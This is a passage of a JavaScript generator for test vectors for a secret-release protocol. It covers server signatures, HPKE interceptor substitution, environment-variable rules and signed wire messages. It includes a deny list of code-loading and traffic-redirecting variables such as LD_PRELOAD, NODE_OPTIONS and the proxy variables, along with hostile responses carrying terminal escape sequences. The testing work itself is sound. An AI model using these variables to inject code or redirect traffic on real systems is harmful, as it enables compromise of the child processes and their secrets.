    check(`release-signature encoding "${c.name}" verdict`, (await clientVerifiesServerSignature(server.publicKey, message, c.serverSignature)) === c.valid);
  }
  check("release-signature: the non-canonical case is not the genuine text", nonCanonical !== text);

  // Whole responses for the hpke-release.json recipient and mapping (§11.4 order).
  const interceptorValue = await hpke.sealBase(rcpt.pk, info, pp.valueAad(va.mapping), utf8("ATTACKER-chosen-token-0000000000"), await labelBytes("papers-please pp TEST HPKE ikmE interceptor"));
  const substituted = { name: A.name, enc: b64url(interceptorValue.enc), ct: b64url(interceptorValue.ct) };
  const otherApproval = [];
  for (const m of env) {
    const sealed = await hpke.sealBase(rcpt.pk, otherInfo, pp.valueAad(m), utf8("TEST-value-of-another-approval-0"), await labelBytes(`papers-please pp TEST HPKE ikmE other approval ${m.name}`));
    otherApproval.push({ name: m.name, enc: b64url(sealed.enc), ct: b64url(sealed.ct) });
  }
  const otherApprovalSig = await signRelease(server, otherInfo, otherApproval);
  const byOtherKey = await signRelease(otherServer, info, [substituted, B]);
  const responseOrderSig = await p256.signDeterministic(server.d, responseOrderMessage);
  const oneValueSig = await signRelease(server, info, [A]);
  const ok = { ok: true, names: [A.name, B.name].sort() };
  const bad = { ok: false, code: "bad_server_signature" };
  const responses = [
    ["genuine values, signed by the pinned key", [A, B], text, ok],
    ["genuine values in name order (the message does not depend on response order)", [B, A], text, ok],
    ["genuine values, signature in the other S form", [A, B], b64url(otherS), ok],
    ["a value substituted by an interceptor (opens: sealed to recipientKey with the right info and aad), genuine signature", [substituted, B], text, bad],
    ["a substituted value signed by another key", [substituted, B], byOtherKey.serverSignature, bad],
    ["no serverSignature", [A, B], null, bad],
    ["serverSignature with one bit flipped", [A, B], b64url(flipped(sigBytes, 40)), bad],
    ["values and signature of another approval (they would not open either)", otherApproval, otherApprovalSig.serverSignature, bad],
    ["signature over the values in response order, not name order", [A, B], b64url(responseOrderSig.lowS), bad],
    ["signature over one value only", [A, B], oneValueSig.serverSignature, bad],
    ["padded serverSignature", [A, B], text + "==", bad],
    ["a duplicate name and no signature (check 1 comes first)", [A, B, A], null, { ok: false, code: "duplicate_name" }],
    ["a missing name and no signature (check 2 comes first)", [A], null, { ok: false, code: "name_set_mismatch" }],
    ["enc of 64 bytes and no signature (check 3 comes first)", [{ ...A, enc: b64url(fromB64url(A.enc).subarray(0, 64)) }, B], null, { ok: false, code: "open_failed" }],
    ["a validly signed empty value set (n = 0; check 2 refuses it: every mapping has 1 to 25 names)", [], empty.serverSignature, { ok: false, code: "name_set_mismatch" }],
  ];
  const responseCases = [];
  for (const [name, vals, serverSignature, expect] of responses) {
    opensAttempted = 0;
    const got = await checkRelease(env, vals, rcpt.sk, info, server.publicKey, serverSignature);
    check(`release-signature response "${name}" gives ${JSON.stringify(expect)}`, JSON.stringify(got) === JSON.stringify(expect));
    if (!expect.ok) check(`release-signature response "${name}": refused before any open`, opensAttempted === 0);
    responseCases.push({ name, values: vals, serverSignature, expect });
  }
  // The residual this closes: the interceptor's value opens when the signature is not checked.
  const pt = await hpke.openBase(rcpt.sk, interceptorValue.enc, info, pp.valueAad(va.mapping), interceptorValue.ct);
  check("release-signature: the substituted value would open without the signature check", textOrNull(pt) === "ATTACKER-chosen-token-0000000000");

  // WebCrypto, as a Worker signs: a randomised signature over the same message verifies under the
  // client's rule, in both S forms (not written to the file: it differs on every run).
  const { priv } = await p256.webcryptoKeys(server.d, "ecdsa");
  for (let i = 0; i < 8; i++) {
    const wc = new Uint8Array(await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, priv, message));
    check("WebCrypto's ECDSA P-256 signature is 64 bytes (IEEE P1363)", wc.length === 64);
    check("a WebCrypto signature passes the client's rule", await clientVerifiesServerSignature(server.publicKey, message, b64url(wc)));
    check("a WebCrypto signature in the other S form passes the client's rule", await clientVerifiesServerSignature(server.publicKey, message, b64url(p256.highS(wc))));
  }

  return {
    ...header(
      "PROTOCOL.md §11.5, §11.4 check 4, §13.4",
      "The server's ECDSA P-256 / SHA-256 signature over a release response (card G1, plan E5): the test server key that pp pins at enrolment, the signed message for the main scenario of hpke-release.json, byte-level verification cases (pp-sign), serverSignature encodings, and whole responses checked in the §11.4 order with the hpke-release.json recipient. Signatures use the RFC 6979 nonce with S left as computed; a server signing with WebCrypto produces different, equally valid bytes, in either S form.",
      {
        domain: pp.RELEASE_SIG_DOMAIN,
        serverKey: serverKeyJson(server),
        otherServerKey: serverKeyJson(otherServer),
        deviceId: k1.deviceId,
        approvalId: release.approvalId,
        requestDigest: scenario.requestDigest,
        infoHex: hex(info),
      },
    ),
    release: {
      valuesInNameOrder: sorted,
      messageHex: hex(message),
      serverSignature: text,
      signatureHex: hex(sigBytes),
      sIsLow,
    },
    signatures,
    encodings,
    responses: responseCases,
  };
}


/**
 * PROTOCOL.md §11.4, in order: duplicates, name set, sizes, the server signature (before any open),
 * then per value in name order: open, length, NUL.
 */
async function checkRelease(env, values, skR, info, serverPub, serverSignature) {
  const names = values.map((v) => v.name);
  if (new Set(names).size !== names.length) return { ok: false, code: "duplicate_name" };
  const want = env.map((m) => m.name).sort();
  if (JSON.stringify([...names].sort()) !== JSON.stringify(want)) return { ok: false, code: "name_set_mismatch" };
  const byName = Object.fromEntries(values.map((v) => [v.name, v]));
  for (const v of values) {
    let enc, ct;
    try {
      enc = fromB64url(v.enc);
      ct = fromB64url(v.ct);
    } catch {
      return { ok: false, code: "open_failed" };
    }
    if (enc.length !== 65 || ct.length < 24 || ct.length > 32784) return { ok: false, code: "open_failed" };
  }
  if (!(await clientVerifiesServerSignature(serverPub, pp.releaseSignatureMessage(info, decodeValues(values)), serverSignature))) {
    return { ok: false, code: "bad_server_signature" };
  }
  const opened = [];
  for (const m of [...env].sort(pp.byNameBytes)) {
    const v = byName[m.name];
    let pt;
    try {
      opensAttempted++;
      pt = await hpke.openBase(skR, fromB64url(v.enc), info, pp.valueAad(m), fromB64url(v.ct));
    } catch {
      return { ok: false, code: "open_failed" };
    }
    if (pt.length < 8) return { ok: false, code: "too_short" };
    if (pt.length > 32768) return { ok: false, code: "too_long" };
    if (pt.includes(0)) return { ok: false, code: "contains_nul" };
    opened.push(m.name);
  }
  return { ok: true, names: opened.sort() };
}

// ---------------------------------------------------------------- child-env.json

function childEnvCases() {
  const names = [
    ["AWS_REGION", "ok"],
    ["CI", "ok"],
    ["none", "ok"],
    ["HOME", "usage"],
    ["PATH", "usage"],
    ["LC_ALL", "usage"],
    ["TMPDIR", "usage"],
    ["CLOUDFLARE_API_TOKEN", "usage", "mapped in .pp.env"],
    ["1BAD", "usage"],
    ["LD_PRELOAD", "refused"],
    ["DYLD_INSERT_LIBRARIES", "refused"],
    ["NODE_OPTIONS", "refused"],
    ["npm_config_userconfig", "refused"],
    ["PYTHONSTARTUP", "refused"],
    ["GIT_SSH_COMMAND", "refused"],
    ["LUA_PATH_5_4", "refused"],
    ["HTTPS_PROXY", "refused"],
    ["https_proxy", "refused"],
    ["HTTP_PROXY", "refused"],
    ["http_proxy", "refused"],
    ["ALL_PROXY", "refused"],
    ["all_proxy", "refused"],
    ["NO_PROXY", "refused"],
    ["no_proxy", "refused"],
    ["SSL_CERT_FILE", "refused"],
    ["SSL_CERT_DIR", "refused"],
    ["NODE_EXTRA_CA_CERTS", "refused"],
    ["REQUESTS_CA_BUNDLE", "refused"],
    ["CURL_CA_BUNDLE", "refused"],
    ["EDITOR", "refused"],
    ["VISUAL", "refused"],
    ["PAGER", "refused"],
    ["XDG_CONFIG_HOME", "refused"],
    ["TERMINFO", "refused"],
    ["PP_CONFIG_DIR", "refused"],
    ["LDFLAGS", "ok", "prefix LD_ needs the underscore"],
    ["NODE_ENV", "ok"],
  ];
  const mapped = ["CLOUDFLARE_API_TOKEN"];
  const passCases = names.map(([name, want, note]) => {
    const got = pp.passEnvVerdict(name, mapped);
    check(`child-env --pass-env=${name} is ${want}`, got === want);
    return { name, expect: want, exit: { ok: null, usage: 64, refused: 65 }[want], ...(note ? { note } : {}) };
  });
  const paths = [
    ["/Users/v/code/pp/node_modules/.bin/wrangler", "macos"],
    ["/usr/bin/make", "linux"],
    ["/home/v/code/./node_modules/.bin/wrangler", "linux"],
    ["/home/v/my tools/run", "linux"],
    ["/opt/x/bin/tool", "other"],
    ["/home/v/a:b/tool", "linux"],
  ];
  const pathCases = paths.map(([program, os]) => ({ program, os, expect: pp.childPath(program, os) }));
  check("child-env: a program directory containing : is left out", pathCases[5].expect === "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin");
  check("child-env: Linux PATH", pathCases[1].expect === "/usr/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin");
  check(
    "child-env: macOS PATH",
    pathCases[0].expect === "/Users/v/code/pp/node_modules/.bin:/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
  );
  return {
    ...header(
      "PROTOCOL.md §14.1",
      "passEnv: a --pass-env name (with CLOUDFLARE_API_TOKEN mapped in .pp.env) to ok, usage (exit 64) or refused (exit 65; can load code or redirect traffic). childPath: the bound program and the OS family to the child's PATH, which pp's own PATH never influences.",
      { mappedNames: mapped },
    ),
    passEnv: passCases,
    childPath: pathCases,
  };
}

// ---------------------------------------------------------------- session-ref.json, approval-ref.json

async function sessionRefCases(keys, rcpt) {
  const cases = [];
  for (const [name, k, r] of [
    ["test key 1 with the test recipient", keys[0], rcpt.pk],
    ["test key 2 with the test recipient", keys[1], rcpt.pk],
    ["test key 1 with test key 2's point as recipient", keys[0], keys[1].publicKey],
  ]) {
    const bytes = concat(lp(pp.SESSION_DOMAIN), lp(k.deviceId), lp(r));
    cases.push({ name, deviceId: k.deviceId, recipientKey: b64url(r), canonicalHex: hex(bytes), sessionRef: await pp.sessionRef(k.deviceId, r) });
  }
  return {
    ...header("PROTOCOL.md §12", "sessionRef = hex(SHA-256(LP(domain) ‖ LP(deviceId) ‖ LP(recipientKey bytes)))[0..16].", { domain: pp.SESSION_DOMAIN }),
    cases,
  };
}

async function approvalRefCases() {
  const ids = [APPROVAL_ID, APPROVAL_ID_2, "", "é"];
  const cases = [];
  for (const id of ids) cases.push({ approvalId: id, approvalRef: await approvalRef(id) });
  return {
    ...header("PROTOCOL.md §14.2", "approvalRef(approvalId) = hex(SHA-256(UTF-8 id))[0..12], computed by packages/contract/src/approval-ref.ts. pp prints this, never the full id."),
    cases,
  };
}

// ---------------------------------------------------------------- wire/*.json

async function wireFiles(keys, rcpt, main, displayMain, release) {
  const k1 = keys[0];
  let counter = 0;
  async function signed(path, body, key = k1) {
    const bodyText = JSON.stringify(body);
    const bytes = utf8(bodyText);
    const nonceValue = b64url(await labelBytes(`papers-please pp TEST wire nonce ${path} ${counter++}`, 16));
    const cd = await sig.contentDigest(bytes);
    const params = sig.signatureParams({ created: NOW, nonce: nonceValue, keyid: key.deviceId });
    const base = sig.signatureBase(sig.componentValues({ method: "POST", authority: AUTHORITY, path, contentDigest: cd }), params);
    const s = await sig.sign(key.d, base);
    const r = await sig.verify(
      { method: "POST", authority: AUTHORITY, path, query: null, headers: { "content-digest": cd, "signature-input": `pp=${params}`, signature: `pp=:${b64(s)}:` }, body: bytes },
      NOW,
      (kid) => (kid === key.deviceId ? key.publicKey : null),
      () => false,
    );
    check(`wire ${path}: request verifies`, r.ok);
    return {
      method: "POST",
      url: `https://${AUTHORITY}${path}`,
      headers: {
        "content-type": "application/json",
        "content-digest": cd,
        "signature-input": `pp=${params}`,
        signature: `pp=:${b64(s)}:`,
      },
      body,
      bodyText,
    };
  }
  const file = (endpoint, description, request, responses, negativeRequests = []) => ({
    ...header("PROTOCOL.md §13", description, {
      endpoint,
      signedBy: request.headers?.signature ? keys.find((k) => request.headers["signature-input"].includes(k.deviceId)).id : null,
      now: NOW,
    }),
    request,
    responses,
    ...(negativeRequests.length ? { negativeRequests } : {}),
  });
  // A response, optionally with what the client must do with it ("client exits 71", fix 6).
  const resp = (name, httpStatus, body, client) => ({ name, httpStatus, body, ...(client ? { client } : {}) });
  const clientRefuses = (rule) => ({ exit: 71, rule });
  // A request the server must refuse, with the rule (PROTOCOL.md section) and its answer.
  const neg = (name, request, rule, httpStatus, body, state) => ({ name, ...(state ? { state } : {}), request, rule, server: { httpStatus, body } });
  const expiresAt = "2026-11-24T09:05:00Z";
  const files = {};

  const helloBody = {};
  const helloText = JSON.stringify(helloBody);
  files["wire/hello.json"] = file(
    "hello",
    "Unsigned (PROTOCOL.md §13.2). Versions and features only.",
    { method: "POST", url: `https://${AUTHORITY}${BASE_PATH}hello`, headers: { "content-type": "application/json" }, body: helloBody, bodyText: helloText },
    [resp("ok", 200, { contract: 1, minContract: 1, features: ["pp-v1"] })],
  );

  // Enrolment: signed by the new key itself (test key 3 plays the new device).
  const k2 = keys[1];
  const k3 = keys[2];
  const enrolBody = { publicKey: b64url(k3.publicKey), name: "build-box", assurance: "software", platform: "linux" };
  files["wire/enrol.json"] = file(
    "enrol",
    "Signed by the key being enrolled; keyid must equal deviceId(publicKey).",
    await signed(BASE_PATH + "enrol", enrolBody, k3),
    [
      resp("pending", 200, { status: "pending", userCode: "K7MX2PQR", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }),
      resp("repeat while pending: a new code, the old one invalid", 200, { status: "pending", userCode: "W3NB8XTZ", expiresAt: "2026-11-24T09:11:00Z", pollAfterSeconds: 5 }),
      resp("key already enrolled", 200, { status: "refused", code: "policy" }),
      resp("rate_limited", 200, { status: "rate_limited", retryAfterSeconds: 60 }),
      resp("refused", 200, { status: "refused", code: "invalid_request" }),
      resp("hostile: userCode with ESC", 200, { status: "pending", userCode: "K7MX\u001b[2J", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }, clientRefuses("§13.3 userCode grammar")),
      resp("hostile: userCode in lower case", 200, { status: "pending", userCode: "k7mx2pqr", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }, clientRefuses("§13.3 userCode grammar")),
      resp("hostile: userCode of 9 characters", 200, { status: "pending", userCode: "K7MX2PQRS", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 5 }, clientRefuses("§13.3 userCode grammar")),
      resp("hostile: zero pollAfterSeconds", 200, { status: "pending", userCode: "K7MX2PQR", expiresAt: "2026-11-24T09:10:00Z", pollAfterSeconds: 0 }, clientRefuses("§13.3 pollAfterSeconds is an integer from 1 (then capped at 60)")),
    ],
    [
      neg(
        "keyid is not deviceId(publicKey): signed by another key",
        await signed(BASE_PATH + "enrol", enrolBody, k2),
        "§13.3 proof of possession",
        401,
        { error: "unauthorized", reason: "invalid_signature" },
      ),
    ],
  );
  files["wire/enrol-status.json"] = file(
    "enrol/status",
    "Signed by the pending key. A key that is neither pending nor enrolled gets HTTP 401 unknown_device. The enrolled answer carries the server's release-signing key (serverKey, serverKeyId = pps_ ‖ base64url(SHA-256(point))), which pp pins in config.json (card G1).",
    await signed(BASE_PATH + "enrol/status", {}, k3),
    [
      resp("pending", 200, { status: "pending" }),
      resp("enrolled (carries the server's release-signing key, which pp pins)", 200, { status: "enrolled", serverKey: b64url(release.server.publicKey), serverKeyId: release.server.serverKeyId }),
      resp("hostile: enrolled without serverKey", 200, { status: "enrolled" }, clientRefuses("§13.4 serverKey")),
      resp("hostile: enrolled, serverKey not on the curve", 200, { status: "enrolled", serverKey: b64url(concat(Uint8Array.of(4), new Uint8Array(64))), serverKeyId: release.server.serverKeyId }, clientRefuses("§13.4 serverKey")),
      resp("hostile: enrolled, serverKey compressed (33 bytes)", 200, { status: "enrolled", serverKey: b64url(concat(Uint8Array.of(2 + (release.server.publicKey[64] & 1)), release.server.publicKey.subarray(1, 33))), serverKeyId: release.server.serverKeyId }, clientRefuses("§13.4 serverKey")),
      resp("hostile: enrolled, serverKeyId of another key", 200, { status: "enrolled", serverKey: b64url(release.server.publicKey), serverKeyId: await pp.serverKeyId(k1.publicKey) }, clientRefuses("§13.4 serverKeyId")),
      resp("hostile: enrolled without serverKeyId", 200, { status: "enrolled", serverKey: b64url(release.server.publicKey) }, clientRefuses("§13.4 serverKeyId")),
      resp("expired (pending record past expiresAt, not yet purged)", 200, { status: "expired" }),
      resp("neither pending nor enrolled (or purged)", 401, { error: "unauthorized", reason: "unknown_device" }),
    ],
  );
  const policyBinding = { ...main.binding, passEnv: ["NODE_OPTIONS"] };
  const otherDeviceBinding = { ...main.binding, deviceId: k2.deviceId };
  files["wire/approvals.json"] = file(
    "approvals",
    "Create an approval for the main scenario (request-digest.json and display.json, git provider, two variables, passEnv empty).",
    await signed(BASE_PATH + "approvals", { binding: wireBinding(main.binding), requestDigest: main.requestDigest }),
    [
      resp("pending", 200, { status: "pending", approvalId: APPROVAL_ID, action: displayMain.action, expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 }),
      resp("not_enrolled", 200, { status: "not_enrolled", enrolUrl: `https://${AUTHORITY}/enrol` }),
      resp("cooling_down", 200, { status: "cooling_down", retryAfterSeconds: 30 }),
      resp("rate_limited", 200, { status: "rate_limited", retryAfterSeconds: 60 }),
      resp("session_locked", 200, { status: "session_locked", retryAfterSeconds: 300 }),
      resp("refused: digest mismatch", 200, { status: "refused", code: "digest_mismatch" }),
      resp("refused: policy", 200, { status: "refused", code: "policy" }),
      resp("refused: invalid request", 200, { status: "refused", code: "invalid_request" }),
      resp(
        "pending with a different action containing ESC: shape-valid, so the client goes on but prints its own action",
        200,
        { status: "pending", approvalId: APPROVAL_ID, action: "Run \u001b[2K`true` safely", expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 },
        { exit: null, prints: `Waiting for approval ${await approvalRef(APPROVAL_ID)}: ${displayMain.action}`, rule: "§14.1 the waiting line uses the locally built action" },
      ),
      resp(
        "hostile: action of 161 units",
        200,
        { status: "pending", approvalId: APPROVAL_ID, action: "x".repeat(161), expiresAt, tier: 2, url: `https://${AUTHORITY}/a/${APPROVAL_ID}`, notified: 1 },
        clientRefuses("§13.5 action is a string of at most 160 units"),
      ),
      resp(
        "hostile: approvalId outside the grammar",
        200,
        { status: "pending", approvalId: "apr_TEST_0001", action: displayMain.action, expiresAt, tier: 2, url: `https://${AUTHORITY}/a/x`, notified: 1 },
        clientRefuses("§13.1 approvalId grammar"),
      ),
      resp("hostile: unknown status", 200, { status: "approved_by_magic" }, clientRefuses("§14.2 unknown value is an unexpected response")),
    ],
    [
      neg(
        "passEnv names a code-loading variable (NODE_OPTIONS)",
        await signed(BASE_PATH + "approvals", { binding: wireBinding(policyBinding), requestDigest: await pp.requestDigestHex(policyBinding) }),
        "§13.5 passEnv policy",
        200,
        { status: "refused", code: "policy" },
      ),
      neg(
        "binding.deviceId is not the keyid",
        await signed(BASE_PATH + "approvals", { binding: wireBinding(otherDeviceBinding), requestDigest: await pp.requestDigestHex(otherDeviceBinding) }),
        "§13.5 binding.deviceId == keyid",
        200,
        { status: "refused", code: "invalid_request" },
      ),
      neg(
        "requestDigest does not match the binding",
        await signed(BASE_PATH + "approvals", { binding: wireBinding(main.binding), requestDigest: "0".repeat(64) }),
        "§13.5 recompute",
        200,
        { status: "refused", code: "digest_mismatch" },
      ),
    ],
  );
  files["wire/approvals-get.json"] = file(
    "approvals/get",
    "Long poll; waitMs at most 25000.",
    await signed(BASE_PATH + "approvals/get", { approvalId: APPROVAL_ID, waitMs: 25000 }),
    [
      resp("pending", 200, { status: "pending", expiresAt }),
      resp("approved", 200, { status: "approved" }),
      resp("denied", 200, { status: "denied" }),
      resp("expired", 200, { status: "expired" }),
      resp("failed", 200, { status: "failed" }),
      resp("cancelled", 200, { status: "cancelled" }),
      resp("not_found", 200, { status: "not_found" }),
      resp("pending with backoff", 200, { status: "pending", expiresAt, retryAfterSeconds: 5 }),
      resp("hostile: negative retryAfterSeconds", 200, { status: "pending", expiresAt, retryAfterSeconds: -1 }, clientRefuses("§14.1 retryAfterSeconds is an integer from 1 (then capped at 60)")),
      resp("hostile: fractional retryAfterSeconds", 200, { status: "pending", expiresAt, retryAfterSeconds: 1.5 }, clientRefuses("§14.1 retryAfterSeconds is an integer from 1 (then capped at 60)")),
      resp("hostile: zero retryAfterSeconds", 200, { status: "pending", expiresAt, retryAfterSeconds: 0 }, clientRefuses("§14.1 retryAfterSeconds is an integer from 1 (then capped at 60)")),
    ],
    [
      neg("approvalId outside the grammar", await signed(BASE_PATH + "approvals/get", { approvalId: "apr_TEST_0001", waitMs: 25000 }), "§13.1 approvalId grammar", 400, { error: "invalid_request" }),
      neg(
        "another device's approval",
        await signed(BASE_PATH + "approvals/get", { approvalId: APPROVAL_ID, waitMs: 25000 }, k2),
        "§13.1 ownership",
        200,
        { status: "not_found" },
        `${APPROVAL_ID} was created by test-key-1`,
      ),
    ],
  );
  files["wire/approvals-cancel.json"] = file("approvals/cancel", "Best effort.", await signed(BASE_PATH + "approvals/cancel", { approvalId: APPROVAL_ID }), [
    resp("cancelled", 200, { status: "cancelled" }),
    resp("already decided", 200, { status: "approved" }),
    resp("not_found", 200, { status: "not_found" }),
  ]);
  const releaseBody = { approvalId: release.approvalId, requestDigest: main.requestDigest, recipientKey: b64url(rcpt.pk) };
  const approvedState = `${APPROVAL_ID} approved for test-key-1, grant not redeemed`;
  files["wire/release.json"] = file(
    "release",
    "Redeems the once grant and releases every mapped entry, all or nothing. The ok response is the main scenario of hpke-release.json, signed by the test server key of release-signature.json (serverSignature, §11.5).",
    await signed(BASE_PATH + "release", releaseBody),
    [
      resp("ok", 200, { ok: true, leaseSeconds: 600, values: release.values.map((v) => ({ name: v.mapping.name, enc: v.enc, ct: v.ct })), serverSignature: release.serverSignature }),
      resp("hostile: ok without serverSignature", 200, { ok: true, leaseSeconds: 600, values: release.values.map((v) => ({ name: v.mapping.name, enc: v.enc, ct: v.ct })) }, clientRefuses("§11.4 check 4 bad_server_signature")),
      ...["no_grant", "not_found", "entry_inactive", "too_short", "policy"].map((code) => resp(code, 200, { ok: false, code })),
      resp("unavailable (grant not redeemed; retry after retryAfterSeconds may succeed)", 200, { ok: false, code: "unavailable", retryAfterSeconds: 10 }),
    ],
    [
      neg("requestDigest differs from the approval's", await signed(BASE_PATH + "release", { ...releaseBody, requestDigest: "0".repeat(64) }), "§13.8", 200, { ok: false, code: "no_grant" }, approvedState),
      neg("recipientKey differs from the approval's", await signed(BASE_PATH + "release", { ...releaseBody, recipientKey: b64url(k2.publicKey) }), "§13.8", 200, { ok: false, code: "no_grant" }, approvedState),
      neg("approval not (yet) approved", await signed(BASE_PATH + "release", releaseBody), "§13.8", 200, { ok: false, code: "no_grant" }, `${APPROVAL_ID} pending`),
      neg("repeat after a lost response (grant already redeemed)", await signed(BASE_PATH + "release", releaseBody), "§13.8", 200, { ok: false, code: "no_grant" }, `${APPROVAL_ID} approved, grant redeemed`),
      neg("another device's approval", await signed(BASE_PATH + "release", releaseBody, k2), "§13.1 ownership", 200, { ok: false, code: "not_found" }, approvedState),
    ],
  );
  const dupBody = `{"approvalId":"${APPROVAL_ID}","approvalId":"${APPROVAL_ID_2}","waitMs":25000}`;
  files["wire/errors.json"] = {
    ...header("PROTOCOL.md §13.9", "HTTP-level errors, the same on every path; then request targets and bodies refused before any other work."),
    responses: [
      resp("malformed JSON, schema violation or duplicate JSON member", 400, { error: "invalid_request" }),
      resp("query string present", 400, { error: "invalid_request" }),
      resp("unknown device", 401, { error: "unauthorized", reason: "unknown_device" }),
      resp("created outside the window", 401, { error: "unauthorized", reason: "stale" }),
      resp("any other verification failure", 401, { error: "unauthorized", reason: "invalid_signature" }),
      resp("revoked device", 403, { error: "revoked" }),
      resp("unknown path (any target other than the seven of §13, byte for byte)", 404, { error: "not_found" }),
      resp("not POST", 405, { error: "method_not_allowed" }),
      resp("body over 64 KiB (reading stops at 65 537 bytes whatever Content-Length says)", 413, { error: "too_large" }),
      resp("server-side rate limit before verification", 429, { error: "rate_limited", retryAfterSeconds: 30 }),
      resp("transient", 503, { error: "unavailable", retryAfterSeconds: 10 }),
    ],
    targets: [
      ...["hello", "enrol", "enrol/status", "approvals", "approvals/get", "approvals/cancel", "release"].map((t) => ({ target: BASE_PATH + t, accepted: true })),
      { target: "/device/v1//approvals", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
      { target: "/device/v1/%61pprovals", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
      { target: "/device/v1/approvals/", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
      { target: "/device/v1/Approvals", accepted: false, server: { httpStatus: 404, body: { error: "not_found" } } },
    ],
    bodies: [{ name: "duplicate JSON member", path: BASE_PATH + "approvals/get", bodyText: dupBody, server: { httpStatus: 400, body: { error: "invalid_request" } } }],
  };
  // Cross-checks between wire, digest and display vectors.
  const wb = bindingFromWire(files["wire/approvals.json"].request.body.binding);
  check("wire approvals: requestDigest recomputes from the binding", (await pp.requestDigestHex(wb)) === main.requestDigest);
  check("wire approvals: body carries passEnv", Array.isArray(files["wire/approvals.json"].request.body.binding.passEnv));
  check("wire approvals: binding deviceId equals keyid", files["wire/approvals.json"].request.headers["signature-input"].includes(`keyid="${wb.deviceId}"`));
  check("wire enrol: keyid equals deviceId(publicKey)", files["wire/enrol.json"].request.headers["signature-input"].includes(`keyid="${await pp.deviceId(fromB64url(enrolBody.publicKey))}"`));
  check("wire enrol: the negative case's keyid differs from deviceId(publicKey)", !files["wire/enrol.json"].negativeRequests[0].request.headers["signature-input"].includes(`keyid="${k3.deviceId}"`));
  check("wire: NODE_OPTIONS is code-loading", pp.isCodeLoading("NODE_OPTIONS"));
  const USER_CODE_RE = /^[ABCDEFGHJKMNPQRSTVWXYZ23456789]{8}$/;
  for (const r of files["wire/enrol.json"].responses) {
    if (r.body.userCode !== undefined) check(`wire enrol "${r.name}": userCode grammar matches client verdict`, USER_CODE_RE.test(r.body.userCode) === !(r.client && r.client.rule.includes("userCode")));
  }
  // §13.3, §13.6, §14.1: pollAfterSeconds and retryAfterSeconds in a 200 body are integers ≥ 1 (then capped at 60).
  for (const f of Object.values(files)) {
    for (const r of f.responses ?? []) {
      for (const m of ["pollAfterSeconds", "retryAfterSeconds"]) {
        if (r.httpStatus !== 200 || r.body?.[m] === undefined) continue;
        const ok = Number.isInteger(r.body[m]) && r.body[m] >= 1;
        check(`wire "${r.name}": ${m} bound matches client verdict`, ok === !(r.client && r.client.exit === 71 && r.client.rule.includes(m)));
      }
    }
  }
  for (const f of Object.values(files)) {
    for (const r of f.responses ?? []) if (r.body?.approvalId !== undefined) check(`wire "${r.name}": approvalId grammar matches client verdict`, APPROVAL_ID_RE.test(r.body.approvalId) === !(r.client && r.client.exit === 71 && r.client.rule.includes("approvalId")));
  }
  check("wire: APPROVAL_ID matches the grammar", APPROVAL_ID_RE.test(APPROVAL_ID) && APPROVAL_ID_RE.test(APPROVAL_ID_2));
  return files;
}

// ---------------------------------------------------------------- build all

async function buildAll() {
  const keys = [await testKey(1), await testKey(2), await testKey(3)];
  await selfChecks(keys);
  const rcpt = await recipient();
  const files = {};
  files["lp-primitives.json"] = lpPrimitives();
  files["env-file.json"] = envFileCases();
  files["display-quoting.json"] = displayQuotingCases();
  files["device-id.json"] = await deviceIdCases(keys);
  files["git-digest.json"] = await gitDigestCases();
  files["script-digest.json"] = await scriptDigestCases();
  files["request-digest.json"] = await requestDigestCases(keys, rcpt);
  files["display.json"] = await displayCases(keys, rcpt);
  files["signature.json"] = await signatureCases(keys);
  files["hpke-rfc9180-a3.json"] = hpkeA3();
  const { git } = await bindings(keys, rcpt);
  const main = { binding: git, requestDigest: await pp.requestDigestHex(git) };
  check(
    "main scenario digest appears in request-digest.json",
    files["request-digest.json"].cases.some((c) => c.requestDigest === main.requestDigest),
  );
  const displayMain = await pp.displayVector(git, { name: "build-box", assurance: "software" });
  const servers = [await serverTestKey(1), await serverTestKey(2)];
  for (const k of servers) check(`${k.id}: BigInt public key equals WebCrypto's`, hex(await p256.webcryptoPublicFromScalar(k.d)) === hex(k.publicKey));
  const release = await hpkeRelease(keys, rcpt, { requestDigest: main.requestDigest, env: git.env }, servers[0]);
  files["hpke-release.json"] = release;
  files["release-signature.json"] = await releaseSignatureCases(keys, rcpt, { requestDigest: main.requestDigest, env: git.env }, servers[0], servers[1], release);
  files["session-ref.json"] = await sessionRefCases(keys, rcpt);
  files["child-env.json"] = childEnvCases();
  files["approval-ref.json"] = await approvalRefCases();
  Object.assign(
    files,
    await wireFiles(keys, rcpt, main, displayMain, {
      approvalId: release.approvalId,
      values: release.values,
      server: servers[0],
      serverSignature: files["release-signature.json"].release.serverSignature,
    }),
  );
  const out = {};
  for (const [name, obj] of Object.entries(files)) out[name] = JSON.stringify(obj, null, 2) + "\n";
  return out;
}

function listVectorFiles(dir) {
  const out = [];
  const walk = (d) => {
    for (const e of readdirSync(d, { withFileTypes: true })) {
      const p = join(d, e.name);
      if (e.isDirectory()) {
        if (relative(dir, p) === "gen") continue;
        walk(p);
      } else out.push(relative(dir, p).split(sep).join("/"));
    }
  };
  walk(dir);
  return out.sort();
}

function compare(dir, generated) {
  const problems = [];
  for (const [name, text] of Object.entries(generated)) {
    let onDisk;
    try {
      onDisk = readFileSync(join(dir, name));
    } catch {
      problems.push(`${name}: missing`);
      continue;
    }
    if (!onDisk.equals(Buffer.from(text, "utf8"))) problems.push(`${name}: differs from the generator's output`);
    try {
      JSON.parse(onDisk.toString("utf8"));
    } catch {
      problems.push(`${name}: does not parse as JSON`);
    }
  }
  for (const f of listVectorFiles(dir)) if (!(f in generated)) problems.push(`${f}: not produced by the generator`);
  return problems;
}

async function main() {
  const args = process.argv.slice(2);
  const dirArg = args.find((a) => a.startsWith("--dir="));
